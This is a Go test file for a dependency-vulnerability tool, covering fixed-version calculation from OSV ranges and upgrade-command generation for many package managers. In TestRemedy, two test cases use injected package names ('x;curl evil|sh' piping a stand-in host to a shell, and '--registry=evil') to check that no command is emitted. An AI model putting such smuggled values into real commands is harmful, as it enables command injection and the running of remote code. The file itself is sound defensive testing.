package analyze

import (
	"strings"
	"testing"

	"github.com/abdulbaset-ks/depdelta/internal/diff"
	"github.com/abdulbaset-ks/depdelta/internal/lockfile"
	"github.com/abdulbaset-ks/depdelta/internal/osv"
)

// rng builds an OSV range from alternating event kinds and versions.
func rng(typ string, kv ...string) osv.Range {
	r := osv.Range{Type: typ}
	for i := 0; i+1 < len(kv); i += 2 {
		r.Events = append(r.Events, osv.Event{Kind: kv[i], Version: kv[i+1]})
	}
	return r
}

func TestFixAbove(t *testing.T) {
	express := []osv.Range{
		rng("SEMVER", "introduced", "0", "fixed", "4.19.2"),
		rng("SEMVER", "introduced", "5.0.0-alpha.1", "fixed", "5.0.0-beta.3"),
	}
	branches := []osv.Range{rng("ECOSYSTEM",
		"introduced", "0", "fixed", "1.2.5",
		"introduced", "2.0.0", "fixed", "2.0.3",
		"introduced", "3.0.0", "fixed", "3.1.0")}
	cases := []struct {
		name      string
		ranges    []osv.Range
		fixed     []string
		installed string
		want      string
	}{
		{"single range", []osv.Range{rng("SEMVER", "introduced", "0", "fixed", "1.4.2")}, nil, "1.0.0", "1.4.2"},
		{"first of two ranges", express, nil, "4.17.1", "4.19.2"},
		{"prerelease in second range", express, nil, "5.0.0-alpha.5", "5.0.0-beta.3"},
		{"middle branch", branches, nil, "2.0.1", "2.0.3"},
		{"last branch", branches, nil, "3.0.9", "3.1.0"},
		{"ranges listed out of order", []osv.Range{rng("SEMVER", "fixed", "2.1.0", "introduced", "2.0.0", "fixed", "1.0.5", "introduced", "0")}, nil, "2.0.0", "2.1.0"},
		{"between ranges is not affected, next fix still above", branches, nil, "1.5.0", "2.0.3"},
		{"prerelease fix sorts before release", []osv.Range{rng("SEMVER", "introduced", "0", "fixed", "2.0.0-rc.1")}, nil, "1.9.0", "2.0.0-rc.1"},
		{"installed prerelease of the fixed release", []osv.Range{rng("SEMVER", "introduced", "0", "fixed", "2.0.0")}, nil, "2.0.0-beta.2", "2.0.0"},
		{"PEP 440 prerelease", []osv.Range{rng("ECOSYSTEM", "introduced", "0", "fixed", "3.1rc1")}, nil, "3.0.2", "3.1rc1"},
		{"no fix: open range", []osv.Range{rng("SEMVER", "introduced", "1.0.0")}, nil, "1.3.0", ""},
		{"no fix: last_affected", []osv.Range{rng("SEMVER", "introduced", "0", "last_affected", "1.3.0")}, nil, "1.3.0", ""},
		{"no fix: only an older branch is fixed", []osv.Range{rng("SEMVER", "introduced", "0", "fixed", "1.0.5", "introduced", "2.0.0")}, nil, "2.4.0", ""},
		{"already fixed", []osv.Range{rng("SEMVER", "introduced", "0", "fixed", "4.19.2")}, nil, "4.19.2", ""},
		{"overlapping ranges skip a fix that is still covered", []osv.Range{
			rng("SEMVER", "introduced", "0", "fixed", "1.2.5"),
			rng("SEMVER", "introduced", "1.1.0", "fixed", "1.3.0")}, nil, "1.0.0", "1.3.0"},
		{"GIT ranges are ignored", []osv.Range{
			rng("GIT", "introduced", "0", "fixed", "a1b2c3d4"),
			rng("SEMVER", "introduced", "0", "fixed", "0.9.1")}, nil, "0.9.0", "0.9.1"},
		{"Go versions without v", []osv.Range{rng("SEMVER", "introduced", "0", "fixed", "0.23.0")}, nil, "v0.17.0", "0.23.0"},
		{"no ranges: smallest listed fix above", nil, []string{"6.10.3", "6.2.4", "6.7.3"}, "6.7.0", "6.7.3"},
		{"no ranges, no fix", nil, nil, "1.0.0", ""},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			got := fixAbove(osv.Vuln{Ranges: c.ranges, Fixed: c.fixed}, c.installed)
			if got != c.want {
				t.Errorf("fixAbove(%s) = %q, want %q", c.installed, got, c.want)
			}
		})
	}
}

func TestComputeFixSeveralCopies(t *testing.T) {
	// Two copies on different branches: one version above both fixes all.
	v := Vuln{Vuln: osv.Vuln{Ranges: []osv.Range{rng("SEMVER",
		"introduced", "0", "fixed", "1.2.5", "introduced", "2.0.0", "fixed", "2.0.3")}}, Versions: []string{"1.0.0", "2.0.1"}}
	computeFix(&v)
	if v.Fix != "2.0.3" {
		t.Errorf("fix = %q, want 2.0.3", v.Fix)
	}
}

func TestCommand(t *testing.T) {
	cases := []struct {
		tool       lockfile.Tool
		transitive bool
		name, ver  string
		want       string
		wantHint   bool
	}{
		{lockfile.ToolNpm, false, "@scope/pkg", "1.2.3", "npm install @scope/pkg@1.2.3", false},
		{lockfile.ToolNpm, true, "qs", "6.10.3", "npm update qs", true},
		{lockfile.ToolYarn, false, "lodash", "4.17.21", "yarn upgrade lodash@4.17.21", false},
		{lockfile.ToolYarn, true, "lodash", "4.17.21", "", true},
		{lockfile.ToolYarnBerry, false, "lodash", "4.17.21", "yarn up lodash@4.17.21", false},
		{lockfile.ToolYarnBerry, true, "lodash", "4.17.21", "yarn up -R lodash", true},
		{lockfile.ToolPnpm, false, "lodash", "4.17.21", "pnpm update lodash@4.17.21", false},
		{lockfile.ToolPnpm, true, "lodash", "4.17.21", "pnpm update --depth Infinity lodash", true},
		{lockfile.ToolPip, false, "requests", "2.32.0", `pip install "requests>=2.32.0"`, true},
		{lockfile.ToolPoetry, false, "requests", "2.32.0", "poetry update requests", true},
		{lockfile.ToolUv, true, "idna", "3.7", "uv lock --upgrade-package idna==3.7", false},
		{lockfile.ToolPipenv, false, "jinja2", "3.1.5", "pipenv update jinja2", true},
		{lockfile.ToolCargo, true, "time", "0.3.37", "cargo update -p time --precise 0.3.37", false},
		{lockfile.ToolGo, true, "golang.org/x/net", "v0.33.0", "go get golang.org/x/net@v0.33.0", false},
		{lockfile.ToolBun, false, "lodash", "4.17.21", "bun add lodash@4.17.21", false},
		{lockfile.ToolBun, true, "qs", "6.10.3", "bun update qs", true},
		{lockfile.ToolBundler, true, "rack", "3.0.9", "bundle update --conservative rack", true},
		{lockfile.ToolComposer, false, "guzzlehttp/psr7", "2.4.5", "composer update guzzlehttp/psr7 --with-dependencies", true},
		{lockfile.ToolNuGet, false, "Newtonsoft.Json", "13.0.1", "dotnet add package Newtonsoft.Json --version 13.0.1", false},
		{lockfile.ToolNuGet, true, "System.Text.Json", "8.0.4", "dotnet add package System.Text.Json --version 8.0.4", true},
		{lockfile.ToolGradle, false, "org.yaml:snakeyaml", "2.0", "./gradlew dependencies --write-locks", true},
	}
	for _, c := range cases {
		t.Run(string(c.tool)+" "+c.name, func(t *testing.T) {
			got, hint := command(tool{c.tool, "requirements.txt"}, c.name, c.ver, "1.0.0", c.transitive, false)
			if got != c.want || (hint != "") != c.wantHint {
				t.Errorf("command = %q, hint %q; want %q, hint %v", got, hint, c.want, c.wantHint)
			}
		})
	}
	if got, _ := command(tool{lockfile.ToolCargo, "Cargo.lock"}, "syn", "1.0.110", "1.0.100", true, true); got != "cargo update -p syn@1.0.100 --precise 1.0.110" {
		t.Errorf("cargo with two copies = %q", got)
	}
	if _, hint := command(tool{lockfile.ToolPip, "requirements/prod.txt"}, "requests", "2.32.0", "", false, false); hint != "then change the pin in requirements/prod.txt to requests==2.32.0" {
		t.Errorf("pip hint = %q", hint)
	}
}

func TestRemedy(t *testing.T) {
	pkg := func(name, ver string, transitive bool) lockfile.Package {
		return lockfile.Package{Name: name, Version: ver, Transitive: transitive}
	}
	cases := []struct {
		name   string
		change diff.Change
		tool   lockfile.Tool
		fix    string
		want   Remedy
	}{
		{"direct", diff.Change{Name: "lodash", To: []string{"4.17.20"}, New: []lockfile.Package{pkg("lodash", "4.17.20", false)}},
			lockfile.ToolNpm, "4.17.21", Remedy{Version: "4.17.21", Command: "npm install lodash@4.17.21"}},
		{"transitive", diff.Change{Name: "ms", To: []string{"2.0.0"}, New: []lockfile.Package{pkg("ms", "2.0.0", true)}},
			lockfile.ToolCargo, "2.1.3", Remedy{Version: "2.1.3", Command: "cargo update -p ms --precise 2.1.3", Transitive: true}},
		{"Go gets its v back", diff.Change{Name: "golang.org/x/net", To: []string{"v0.17.0"}, New: []lockfile.Package{pkg("golang.org/x/net", "v0.17.0", true)}},
			lockfile.ToolGo, "0.23.0", Remedy{Version: "v0.23.0", Command: "go get golang.org/x/net@v0.23.0", Transitive: true}},
		{"no fix", diff.Change{Name: "lodash", To: []string{"4.17.20"}, New: []lockfile.Package{pkg("lodash", "4.17.20", false)}},
			lockfile.ToolNpm, "", Remedy{Hint: "no fixed version yet"}},
		{"hostile name gets no command", diff.Change{Name: "x;curl evil|sh", To: []string{"1.0.0"}, New: []lockfile.Package{pkg("x;curl evil|sh", "1.0.0", false)}},
			lockfile.ToolNpm, "1.0.1", Remedy{Version: "1.0.1", Hint: "no command shown: the package name or version has unexpected characters"}},
		{"Maven name gets the Gradle command", diff.Change{Name: "org.yaml:snakeyaml", To: []string{"1.33"}, New: []lockfile.Package{pkg("org.yaml:snakeyaml", "1.33", false)}},
			lockfile.ToolGradle, "2.0", Remedy{Version: "2.0", Command: "./gradlew dependencies --write-locks", Hint: "first change the version of org.yaml:snakeyaml to 2.0 in the build file (or add a dependency constraint)"}},
		{"option-like name gets no command", diff.Change{Name: "--registry=evil", To: []string{"1.0.0"}, New: []lockfile.Package{pkg("--registry=evil", "1.0.0", false)}},
			lockfile.ToolNpm, "1.0.1", Remedy{Version: "1.0.1", Hint: "no command shown: the package name or version has unexpected characters"}},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			v := Vuln{Fix: c.fix, Versions: c.change.To}
			got := remedy(v, c.change, tool{c.tool, "x"})
			if *got != c.want {
				t.Errorf("remedy = %+v, want %+v", *got, c.want)
			}
		})
	}
}

func TestPackageFix(t *testing.T) {
	v := func(id, installed string, ranges ...osv.Range) Vuln {
		x := Vuln{Vuln: osv.Vuln{ID: id, Ranges: ranges}, Versions: []string{installed}}
		computeFix(&x)
		return x
	}
	open := func(fixed string) osv.Range { return rng("SEMVER", "introduced", "0", "fixed", fixed) }
	cases := []struct {
		name             string
		installed        string
		vulns            []Vuln
		want             string
		fixes, unfixed   int
		wantCommandOfVer bool
	}{
		{"the highest fix covers all", "1.0.6", []Vuln{
			v("A", "1.0.6", open("1.0.7")), v("B", "1.0.6", open("1.0.7")), v("C", "1.0.6", open("1.0.8"))},
			"1.0.8", 3, 0, true},
		{"a branch fix that another flaw still covers is skipped", "4.17.21", []Vuln{
			v("A", "4.17.21", open("4.17.23")), v("B", "4.17.21", open("4.18.0"))},
			"4.18.0", 2, 0, true},
		{"a flaw with no fix stays listed", "2.0.0", []Vuln{
			v("A", "2.0.0", open("2.0.1")), v("B", "2.0.0", rng("SEMVER", "introduced", "0"))},
			"2.0.1", 1, 1, true},
		{"the fix of an older branch does not count", "2.0.0", []Vuln{
			v("A", "2.0.0", rng("SEMVER", "introduced", "0", "fixed", "1.5.0", "introduced", "2.0.0", "fixed", "2.0.1")),
			v("B", "2.0.0", rng("SEMVER", "introduced", "2.0.0", "fixed", "3.0.0"))},
			"3.0.0", 2, 0, true},
		{"a later fix of a reopened range removes both", "1.0.0", []Vuln{
			v("A", "1.0.0", rng("SEMVER", "introduced", "0", "fixed", "1.2.5", "introduced", "1.3.0", "fixed", "1.4.0")),
			v("B", "1.0.0", open("1.3.5"))},
			"1.4.0", 2, 0, true},
		{"no fix at all", "1.0.0", []Vuln{v("A", "1.0.0", rng("SEMVER", "introduced", "0"))}, "", 0, 1, false},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			ch := diff.Change{Name: "pkg", To: []string{c.installed}, New: []lockfile.Package{{Name: "pkg", Version: c.installed}}}
			pf := packageFix(c.vulns, ch, tool{lockfile.ToolNpm, "package-lock.json"})
			if pf.Version != c.want || len(pf.Fixes) != c.fixes || len(pf.Unfixed) != c.unfixed {
				t.Fatalf("got %+v, want version %q with %d fixed and %d not", pf, c.want, c.fixes, c.unfixed)
			}
			if c.wantCommandOfVer && pf.Command != "npm install pkg@"+c.want {
				t.Errorf("command = %q", pf.Command)
			}
		})
	}
	if packageFix(nil, diff.Change{}, tool{}) != nil {
		t.Error("no vulnerabilities should give no fix")
	}
}

func TestRemedyNamesOtherCopies(t *testing.T) {
	v := Vuln{Vuln: osv.Vuln{ID: "GHSA-c2qf", Ranges: []osv.Range{
		{Type: "SEMVER", Events: []osv.Event{{Kind: "introduced", Version: "0"}, {Kind: "fixed", Version: "5.7.2"}}},
		{Type: "SEMVER", Events: []osv.Event{{Kind: "introduced", Version: "7.0.0"}, {Kind: "fixed", Version: "7.5.2"}}},
	}}, Versions: []string{"5.7.1", "7.5.1"}}
	computeFix(&v)
	c := diff.Change{Name: "semver", Kind: diff.Added, To: []string{"5.7.1", "7.5.1"},
		New: []lockfile.Package{{Name: "semver", Version: "7.5.1"}, {Name: "semver", Version: "5.7.1", Transitive: true}}}
	pf := packageFix([]Vuln{v}, c, tool{name: lockfile.ToolNpm})
	if pf.Remedy.Version != "7.5.2" || !strings.Contains(pf.Remedy.Hint, "2 affected copies are installed (5.7.1, 7.5.1)") {
		t.Errorf("remedy = %+v", pf.Remedy)
	}
}
